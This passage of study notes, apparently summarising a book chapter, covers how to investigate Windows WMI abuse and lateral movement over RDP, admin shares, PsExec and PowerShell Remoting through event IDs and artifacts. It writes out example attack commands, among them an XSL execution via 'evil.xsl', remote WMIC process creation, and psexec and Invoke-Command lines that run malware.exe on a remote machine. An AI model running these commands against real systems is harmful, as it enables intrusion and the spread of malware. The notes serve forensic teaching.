| XSL (Extensible Stylesheet Language) Script Execution | Abusing WMIC or MSXSL to execute code through XSL processing.                                     | `wmic process list /FORMAT:evil.xsl`                                                                                                       |

**4. Lateral Movement**

Attackers can use remote WMI execution to run commands on another machine using available credentials and remote access permissions.

Example using WMIC:

```
wmic /node:192.168.1.10 process call create "cmd.exe /c whoami"
```

The attacker can specify remote credentials using WMIC's `/USER` and `/PASSWORD` options when required.

**Important:**
- Remote WMI commonly uses DCOM/RPC, involving TCP 135 and dynamic RPC ports.
- Authentication and connectivity depend on the environment and security configuration.
- WMIC is deprecated and may not be available on newer Windows installations.

---

### 10. Key Investigation Artifacts

| Artifact                 | What to Investigate                                                     |
| ------------------------ | ----------------------------------------------------------------------- |
| WMI-Activity/Operational | Event ID 5861 and available WMI activity details.                       |
| Sysmon Event 19          | WMI Event Filter registration.                                          |
| Sysmon Event 20          | WMI Event Consumer registration.                                        |
| Sysmon Event 21          | Filter-to-Consumer binding.                                             |
| Security Event 4688      | Execution of `wmic.exe`, `mofcomp.exe`, and suspicious child processes. |
| `WmiPrvSE.exe`           | Parent process and child-process relationships.                         |
| `Scrcons.exe`            | Possible ActiveScriptEventConsumer execution.                           |
| `OBJECTS.DATA`           | WMI Repository forensic artifact.                                       |
| AutoRecover directory    | Potential MOF file residue.                                             |
| CIMOM Registry Key       | References to AutoRecover MOFs.                                         |
| PowerShell Logs          | Suspicious WMI-related PowerShell activity.                             |

---

### Final Concept — What You Should Remember

WMI is not just a Windows management interface. It can be abused across multiple stages of the attack lifecycle.

The most important distinctions are:

| Concept                     | What to Remember                                     |
| --------------------------- | ---------------------------------------------------- |
| WMI Client                  | Initiates WMI requests.                              |
| `WmiPrvSE.exe`              | Processes WMI requests on the system.                |
| `__EventFilter`             | Defines WHEN execution occurs.                       |
| `__EventConsumer`           | Defines WHAT executes.                               |
| `__FilterToConsumerBinding` | Connects the Filter and Consumer.                    |
| MOF                         | Can define WMI classes and instances.                |
| WMI Repository              | Stores WMI-related definitions and instances.        |
| Sysmon 19/20/21             | Provides specific WMI subscription telemetry.        |
| Event 5861                  | Provides additional WMI-Activity evidence.           |
| `Scrcons.exe`               | Associated with ActiveScriptEventConsumer execution. |

**Final Principle:**

Don't investigate WMI Persistence by looking only for suspicious executables.

Investigate the WMI objects, their relationships, the commands they execute, the processes they spawn, and the artifacts they leave behind.

---
# Part 2: Investigating Lateral Movement Techniques

Lateral Movement occurs when an attacker moves from an initially compromised machine to other systems within the network.

The attacker may use compromised credentials, legitimate administrative tools, or remote management protocols to access additional machines.

The primary investigation objective is to identify:

- The source machine initiating the connection.
- The target machine receiving the connection.
- The account used for authentication.
- The remote access mechanism.
- The processes executed on the target machine.

**Important Concept: Source vs. Target**

A lateral movement investigation should not focus on the target machine alone.

You need to correlate telemetry from both sides whenever possible.

---
## 5. Remote Desktop Protocol (RDP) Lateral Movement

### Understanding RDP

Remote Desktop Protocol (RDP) allows a user to remotely interact with another Windows machine through a graphical desktop session.

Attackers may abuse RDP using compromised credentials to access other systems within the network.

**Example Network Scenario:**

```
[ Source Machine ]                    [ Target Machine ]

Name: CAT                             Name: SCRANTON
IP: 172.18.39.2                       IP: 10.0.1.4

       |
       |----------- RDP Connection ----------->
       |
```

### RDP Investigation Events

| Host   | Event ID | Description                                                              |
| ------ | -------- | ------------------------------------------------------------------------ |
| Source | 4688     | Process creation showing `mstsc.exe`.                                    |
| Target | 4624     | Successful logon with Type 10.                                           |
| Target | 4778     | Remote session reconnected.                                              |
| Target | 4779     | Remote session disconnected.                                             |
| Target | 4688     | Process creation, potentially including `rdpclip.exe` and `tstheme.exe`. |

**Understanding the Processes:**

- `mstsc.exe`: Microsoft Remote Desktop Connection client, commonly executed on the source machine.
- `rdpclip.exe`: Handles clipboard redirection during an RDP session.
- `tstheme.exe`: Associated with Terminal Services session behavior.

These processes provide supporting evidence of RDP activity, but their presence alone does not establish malicious activity.

### Critical Distinction: Event ID 4624 Workstation Name

When an attacker successfully connects to a target machine using RDP, Windows records:

```
Event ID: 4624
Logon Type: 10
```

Logon Type 10 represents:

```
RemoteInteractive
```

However, there is an important field interpretation issue.

**The Workstation Name Trap**

Analysts may assume that the `Workstation Name` field in Event ID 4624 identifies the attacker's computer.

In the RDP example discussed in the screen, this field can show the target machine's own hostname instead of the actual source hostname.

Therefore, relying on Workstation Name can lead to incorrect attribution.

**How to Identify the Actual Source:**

1. Inspect `Source Network Address` in Event ID 4624.
2. Investigate Event ID 4778 and Event ID 4779.
3. Examine their `Client Name` and `Client Address` fields when available.

**Example:**

```
Event ID 4624:
Logon Type: 10
Source Network Address: 172.18.39.2
```

Then:

```
Event ID 4778:
Client Name: CAT
Client Address: 172.18.39.2
```

This allows the analyst to correlate the remote session with the source machine.

**مهم:** متعتمدش على Workstation Name في RDP 4624 لتحديد جهاز المهاجم. استخدم Source Network Address، وحاول تأكد اسم الجهاز من Client Name في 4778/4779.

---

## 6. Windows Administrative Shares — ADMIN$ and C$

### Understanding Administrative Shares

Windows provides hidden administrative network shares that allow administrators to remotely access specific directories.

Common examples include:

|Share|Default Location|
|---|---|
|`ADMIN$`|Windows installation directory, commonly `C:\Windows`.|
|`C$`|Root of the C drive, commonly `C:\`.|

These shares operate over SMB, typically using:

```
TCP Port 445
```

Attackers with administrative credentials can abuse these shares to transfer files remotely before executing them on the target machine.

### The Administrative Share Investigation Sequence

The book demonstrates the following event correlation:

```
Target Machine:

4624 (Logon Type 3)
       |
       v
4672 (Special Privileges Assigned)
       |
       v
5140 (Network Share Accessed)
       |
       v
5145 (Detailed Share Access)
```

### Understanding the Events

**Event ID 4624 — Network Logon**

A successful network logon may be recorded with:

```
Logon Type: 3
```

This indicates network authentication.

However, Type 3 is not exclusive to administrative share access. It is also used by many other network authentication scenarios.

**Event ID 4672 — Special Privileges Assigned**

Records that special privileges were assigned to a new logon session.

This can help identify privileged accounts involved in remote access.

**Event ID 5140 — A Network Share Object Was Accessed**

Records access to a network share.

For example:

```
Share Name: \\*\ADMIN$
```

This indicates that the user accessed the ADMIN$ share.

However, Event 5140 does not identify individual files accessed inside that share.

**Event ID 5145 — Detailed Network Share Access**

Records a detailed access check against a network share.

An important field is:

```
Relative Target Name
```

This field can reveal the relative path of the file being accessed.

### 5140 vs. 5145

|Event ID|What It Reveals|Investigation Value|
|---|---|---|
|5140|Which network share was accessed.|Identifies access to ADMIN$ or C$.|
|5145|Which relative file path was checked for the requested access.|Provides more detailed information about file-level access.|

### Example from the Book

The APT29 dataset contains:

**Event ID 5140:**

```
User: pbeesly
Share Name: \\*\ADMIN$
```

**Event ID 5145:**

```
Relative Target Name: Temp\python.exe
```

Because ADMIN$ maps to the Windows directory, the relative path can be resolved as:

```
C:\Windows\Temp\python.exe
```

This provides evidence that the user accessed the specified file path through the administrative share.

**Important Technical Distinction:**

Event ID 5145 records an access check and the requested access rights. It does not independently prove that a file transfer successfully completed.

To confirm file creation, correlate with additional telemetry such as Sysmon Event ID 11 or Security Event ID 4663 when appropriately configured.

**بمعنى أبسط:** 5140 بيقولك المهاجم وصل لأي Share، و5145 بيديك تفاصيل أكتر عن الملف اللي حاول يوصل له. لكن متعتبرش إن الملف اتنقل بنجاح لمجرد ظهور 5145.

---

## 7. PsExec Remote Execution

### Understanding PsExec

PsExec is a Microsoft Sysinternals utility designed for remote administration and command execution.

It allows administrators to execute processes on remote Windows systems without manually installing a permanent agent.

However, attackers frequently abuse PsExec for lateral movement and remote payload execution.

**Important:** PsExec is a legitimate, digitally signed Microsoft utility. Its presence does not automatically indicate malicious activity.

### Example Command

```
psexec.exe \\hostB -accepteula -d -c C:\MalwareFolder\malware.exe
```

**Command Breakdown:**

|Argument|Purpose|
|---|---|
|`\\hostB`|Specifies the remote target machine.|
|`-accepteula`|Automatically accepts the license agreement.|
|`-d`|Does not wait for the remote process to terminate.|
|`-c`|Copies the specified executable to the remote system.|

---

### Understanding the Protocols Behind PsExec

PsExec primarily relies on **SMB and RPC** to perform remote execution.

These protocols have different responsibilities:

#### 1. SMB — Server Message Block

SMB is used for network file sharing and named-pipe communication.

In the PsExec scenario, SMB is commonly used to:

- Authenticate to the remote machine.
- Access administrative shares such as `ADMIN$`.
- Transfer the required executable files.
- Provide named-pipe communication.

**Default Port:**

```
TCP 445
```

#### 2. RPC — Remote Procedure Call

RPC allows a program on one machine to request operations from a service running on another machine.

In PsExec, RPC is particularly important for communicating with the remote **Service Control Manager (SCM)**.

The Service Control Manager is responsible for managing Windows services, including:

- Creating services.
- Starting services.
- Stopping services.
- Querying service status.

PsExec uses the **MS-SCMR RPC interface** to request remote service operations.

**Important Technical Detail:**

The remote Service Control Manager can be accessed through the named pipe:

```
\PIPE\svcctl
```

In this scenario, RPC can operate over SMB using the named-pipe transport.

يعني مش لازم تفهم إن RPC هنا معناه بالضرورة اتصال منفصل على Port 135؛ لأن RPC ممكن يشتغل فوق SMB باستخدام Named Pipes.

#### SMB vs. RPC in PsExec

|Protocol|Role|
|---|---|
|SMB|Remote file access, executable transfer, and named-pipe transport.|
|RPC (MS-SCMR)|Communicates with the remote Service Control Manager to create and control services.|

**Network Ports:**

|Port|Purpose|
|---|---|
|TCP 445|SMB and named-pipe communication.|
|TCP 135|RPC Endpoint Mapper, used by certain RPC transports.|
|TCP 49152–65535|Default dynamic RPC port range on modern Windows systems.|

**Important:** The named-pipe RPC communication used for remote service management can travel over TCP 445. Therefore, don't assume every PsExec execution requires a separate connection to TCP 135 or the dynamic RPC port range.

---

### Understanding the PsExec Execution Sequence

PsExec relies on SMB and the remote Service Control Manager to execute commands.

The process generally follows these stages:

#### Stage 1 — Network Authentication

The attacker authenticates to the target machine using SMB.

Relevant event:

```
4624 — Logon Type 3
```

This indicates successful network authentication.

#### Stage 2 — File Staging

PsExec accesses the administrative share and transfers the required files.

Common files include:

```
PSEXESVC.exe
malware.exe
```

The executable is commonly transferred through:

```
\\Target\ADMIN$
```

Relevant events:

```
5140
5145
```

#### Stage 3 — Remote Service Creation Through RPC

After transferring the service executable, PsExec communicates with the remote Service Control Manager.

It uses the MS-SCMR RPC interface through the named pipe:

```
\PIPE\svcctl
```

The remote Service Control Manager receives requests to:

1. Create the `PSEXESVC` service.
2. Configure its service executable path.
3. Start the service.

**Relevant Events:**

```
7045 — A service was installed in the system.
4697 — A service was installed in the system.
```

The service is commonly configured with:

```
Service Start Type: 3
```

This represents Manual / Demand Start.

**Important:** A Start Type of 3 is expected in this PsExec scenario. It does not mean the service was configured for automatic persistence.

#### Stage 4 — Service Execution

After the `PSEXESVC` service is installed, the Service Control Manager starts the service executable.

The expected process relationship is:

```
services.exe
     |
     v
PSEXESVC.exe
```

**Relevant Event:**

`Event ID 4688` — A new process has been created.

The event can record the execution of `PSEXESVC.exe`, with `services.exe` as its parent process.

After starting, the PsExec service also uses named-pipe communication to receive and handle remote execution requests.

**بمعنى أبسط:** الـRPC بيخلّي PsExec يطلب من الـSCM إنشاء وتشغيل Service على الجهاز المستهدف، وبعد تشغيل PSEXESVC بيبدأ التعامل مع طلب تنفيذ الـPayload.

#### Stage 5 — Payload Execution

After `PSEXESVC.exe` starts, it handles the remote execution requested by the attacker.

It can spawn the transferred executable on the target machine.

**Example from the Book:**

```
PSEXESVC.exe
     |
     v
C:\Windows\Temp\python.exe
```

Event ID 4688 records the creation of `python.exe`, allowing the analyst to identify the process spawned by `PSEXESVC.exe`.

The analyst can use the Process ID and Parent Process ID to reconstruct the process relationship.

**Important:** The execution context of the payload depends on the PsExec options and configuration. Do not automatically assume that every payload runs as SYSTEM just because `PSEXESVC` is a service.

**بمعنى أبسط:** مش كفاية تكتشف إن PSEXESVC اتثبت. لازم تعرف هو شغّل إيه بعد كده؛ لأن الـChild Process ممكن يكون هو الـMalware الفعلي.

---

### Complete PsExec Execution Flow

```
Attacker Machine
       |
       | SMB Authentication
       | TCP 445
       |
       v
Target Machine
       |
       | Access ADMIN$
       | Transfer PSEXESVC.exe
       | Transfer Payload
       |
       v
Remote Service Control
       |
       | RPC — MS-SCMR
       | Named Pipe: \PIPE\svcctl
       |
       v
Service Control Manager
       |
       | Create PSEXESVC
       | Start PSEXESVC
       |
       v
PSEXESVC.exe
       |
       | Remote Execution Request
       |
       v
Payload Execution
```

### Complete PsExec Event Sequence

|Stage|Event ID|Investigation Purpose|
|---|---|---|
|Source execution|4688|Identifies `psexec.exe` execution and command line.|
|Target authentication|4624|Records successful network authentication.|
|Share access|5140|Identifies accessed administrative shares.|
|Detailed share access|5145|Provides details about accessed files.|
|Service installation|7045 / 4697|Identifies creation of `PSEXESVC`.|
|Service execution|4688|Records `PSEXESVC.exe` execution.|
|Payload execution|4688|Identifies processes spawned by `PSEXESVC.exe`.|

### Network Investigation Indicators

When investigating possible PsExec activity, examine network connections between the source and target machines.

|Network Evidence|Investigation Value|
|---|---|
|SMB — TCP 445|Identifies possible administrative share access and named-pipe communication.|
|RPC — MS-SCMR|Indicates possible remote Service Control Manager operations.|
|`\PIPE\svcctl`|Named pipe associated with remote service management.|
|`\PIPE\PSEXESVC`|Named pipe used for PsExec service communication.|

**Important:** Network connections to TCP 445 or RPC endpoints alone do not prove PsExec execution. Correlate network telemetry with Windows events and process execution.

---

### Distinguishing Legitimate and Malicious PsExec Usage

PsExec is a legitimate administration tool, and some organizations use it regularly.

Therefore, the investigation should consider the normal behavior of the environment.

Important investigation points:

- Establish a baseline for legitimate PsExec usage.
- Identify whether the user executing PsExec is an authorized administrator.
- Investigate executions outside normal working hours.
- Identify unusual source and target machines.
- Investigate unexpected SMB and RPC activity.
- Focus on the commands and processes spawned by `PSEXESVC.exe`.

**Important Insight:**

The most valuable evidence is not simply the presence of PsExec, but the remote execution activity performed through it.

**ملحوظة:** وجود `PSEXESVC` متوقع في استخدام PsExec، فمتعتبرهوش Malicious لوحده. ركّز على مين شغّله، وعلى الجهاز المستهدف، والـPayload اللي اتنفذ بعده.

---

## 8. PowerShell Remoting — WinRM Lateral Movement

### Understanding PowerShell Remoting

PowerShell Remoting allows users to execute commands on remote Windows systems through the Windows Remote Management (WinRM) protocol.

Attackers abuse this capability to execute commands remotely and move between systems inside the victim's network.

PowerShell Remoting is particularly useful for attackers because:

- PowerShell is already available on Windows systems.
- It provides remote command execution capabilities.
- It uses an encrypted communication channel through WinRM.
- System administrators commonly use it for legitimate administration activities.

### Common PowerShell Remoting Commands

**1. Invoke-Command**

Used to execute commands or scripts on remote computers.

Example from the book:

```
Invoke-Command -ComputerName VICTIM -ScriptBlock {
    Start-Process c:\malwarefolder\malware.exe
} -Credential $credentials
```

This command executes the supplied script block on the remote machine named `VICTIM`.

**2. Enter-PSSession**

Used to establish an interactive remote PowerShell session.

```
Enter-PSSession -ComputerName VICTIM -Credential $credentials
```

This allows the user to interact with the remote system through a PowerShell session.

### Understanding WinRM

PowerShell Remoting relies on Windows Remote Management (WinRM).

Common default ports:

|Protocol|Default Port|
|---|--:|
|HTTP|5985|
|HTTPS|5986|

The communication channel is used to transmit commands between the source and target machines.

### PowerShell Remoting Investigation

As with other lateral movement techniques, the investigation requires examining both the source and target machines.

#### Source Machine Events

The source machine records the PowerShell execution that initiates the remote connection.

##### **Event ID 4688**

Records the execution of:

```
powershell.exe
```

Important information includes:

- Process Name
- Process Command Line
- Parent Process

The command line may reveal the use of:

```
Invoke-Command
Enter-PSSession
```

##### **Events 4104 and 800**

The book also uses these events to investigate the PowerShell commands and scripts executed on the source machine.

|Event ID|Investigation Value|
|---|---|
|4104|Records PowerShell Script Block content.|
|800|Records PowerShell pipeline execution information.|

#### Target Machine Events

The target machine provides important evidence of the remote authentication and execution activity.

##### 1. Event ID 4624 — Successful Network Logon

When PowerShell Remoting authentication succeeds, the target machine records:

```
Event ID: 4624
Logon Type: 3
```

Logon Type 3 represents a Network Logon.

The event may provide:

- Authenticated account.
- Source workstation name.
- Source IP address.
- Logon information.

**Important:** Logon Type 3 is not unique to WinRM. It must be correlated with additional evidence to identify PowerShell Remoting.

##### 2. Event ID 4688 — wsmprovhost.exe Execution

After successful authentication, the remote PowerShell session is handled through:

```
wsmprovhost.exe
```

This is the Windows Remote PowerShell session host process associated with WinRM.

Its role is to receive and execute commands sent from the remote PowerShell session.

**Important Investigation Concept:**

Monitor processes spawned by `wsmprovhost.exe` to identify commands executed remotely.

For example:

```
wsmprovhost.exe
       |
       v
powershell.exe
       |
       v
Suspicious Command Execution
```

The book's example shows `wsmprovhost.exe` spawning `powershell.exe` with an encoded command-line argument.

**بمعنى أبسط:** لو لقيت `wsmprovhost.exe` بيشغّل PowerShell أو CMD، دي علامة مهمة للتحقيق في Remote Execution، خصوصًا لما تكون مرتبطة بـ4624 Type 3 من مصدر غير معتاد.

##### 3. Event ID 4104 — Script Block Logging

The investigation then uses Event ID 4104 to examine the actual PowerShell script content.

In the book's example, the encoded command observed in the process creation event is also represented in the PowerShell Script Block Logging records.

This helps the analyst understand what the remote command actually executed.

##### 4. Event ID 800 — Pipeline Execution

Event ID 800 provides additional information about PowerShell pipeline execution.

The book uses it alongside Event ID 4104 to investigate the commands executed during the remote session.

##### PowerShell Remoting Event Summary

|Host|Event ID|Investigation Purpose|
|---|---|---|
|Source|4688|Identifies PowerShell execution and command line.|
|Source|4104|Records Script Block content.|
|Source|800|Records pipeline execution information.|
|Target|4624|Identifies successful network authentication (Type 3).|
|Target|4688|Identifies `wsmprovhost.exe` and its child processes.|
|Target|4104|Reveals executed PowerShell Script Blocks.|
|Target|800|Provides additional pipeline execution details.|

**Investigation Insight:**

The combination of a successful network logon, `wsmprovhost.exe` execution, suspicious child processes, and PowerShell logging provides stronger evidence of PowerShell Remoting activity than any individual event.

---

# Chapter 7 — Final Summary

## 1. Persistence Techniques

|Technique|Relevant Event IDs|Main Investigation Focus|
|---|---|---|
|Registry Run Keys|4656, 4657|Suspicious Registry access and modifications.|
|Scheduled Tasks|4698|Task creation, XML configuration, triggers, and execution commands.|
|Windows Services|7045, 4697|New service installation, binary path, account, and start type.|
|WMI Event Subscriptions|5861|Suspicious WMI consumers and associated commands.|

## 2. Lateral Movement Techniques

|Technique|Source Machine|Target Machine|Main Investigation Focus|
|---|---|---|---|
|RDP|4688 (`mstsc.exe`)|4624 Type 10, 4778, 4779, 4688|Remote session source and authenticated account.|
|Admin Shares|4688 (`net.exe`, `net1.exe`)|4624 Type 3, 4672, 5140, 5145|Remote share access and file paths.|
|PsExec|4688 (`psexec.exe`)|4624, 5140, 5145, 7045, 4697, 4688|`PSEXESVC.exe` and remotely spawned processes.|
|PowerShell Remoting|4688, 4104, 800|4624 Type 3, 4688, 4104, 800|`wsmprovhost.exe` and remotely executed commands.|

## 3. Key Investigation Concepts

Make sure you understand these distinctions:

1. **4656 vs. 4657:** Registry handle access versus actual Registry value modification.
2. **4698:** The scheduled task XML can reveal its trigger, execution command, and security context.
3. **7045 / 4697:** Service installation events; investigate the binary path and start type.
4. **WMI F-C-B:** Filter, Consumer, and Binding.
5. **RDP 4624:** Do not rely on Workstation Name to identify the source machine; examine Source Network Address and correlate with 4778/4779.
6. **5140 vs. 5145:** Share access versus detailed file-access checks.
7. **PsExec:** Investigate the processes spawned by `PSEXESVC.exe`.
8. **PowerShell Remoting:** Investigate `wsmprovhost.exe` and its child processes.

---
